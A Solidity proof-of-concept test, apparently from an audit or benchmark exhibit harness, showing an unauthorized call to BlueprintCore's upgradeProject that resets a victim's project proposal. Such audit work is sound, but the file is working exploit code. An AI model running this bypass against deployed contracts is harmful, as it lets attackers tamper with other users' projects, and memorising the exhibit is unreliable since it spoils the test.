// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import {BlueprintCore} from "../src/BlueprintCore.sol";

contract Exploit_270_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        bytes32 pid = bytes32(uint256(0x1234));

        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "serverURL");

        (, bytes32 beforeProposal,) = blueprint.getProjectInfo(pid);
        assertTrue(beforeProposal != bytes32(0), "proposal not set");

        bytes memory data = abi.encodeWithSelector(BlueprintCore.upgradeProject.selector, pid);
        bool ok = _bypass("unauthorizedUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, bytes32 afterProposal,) = blueprint.getProjectInfo(pid);
        assertEq(afterProposal, bytes32(0), "proposal not reset");
    }
}
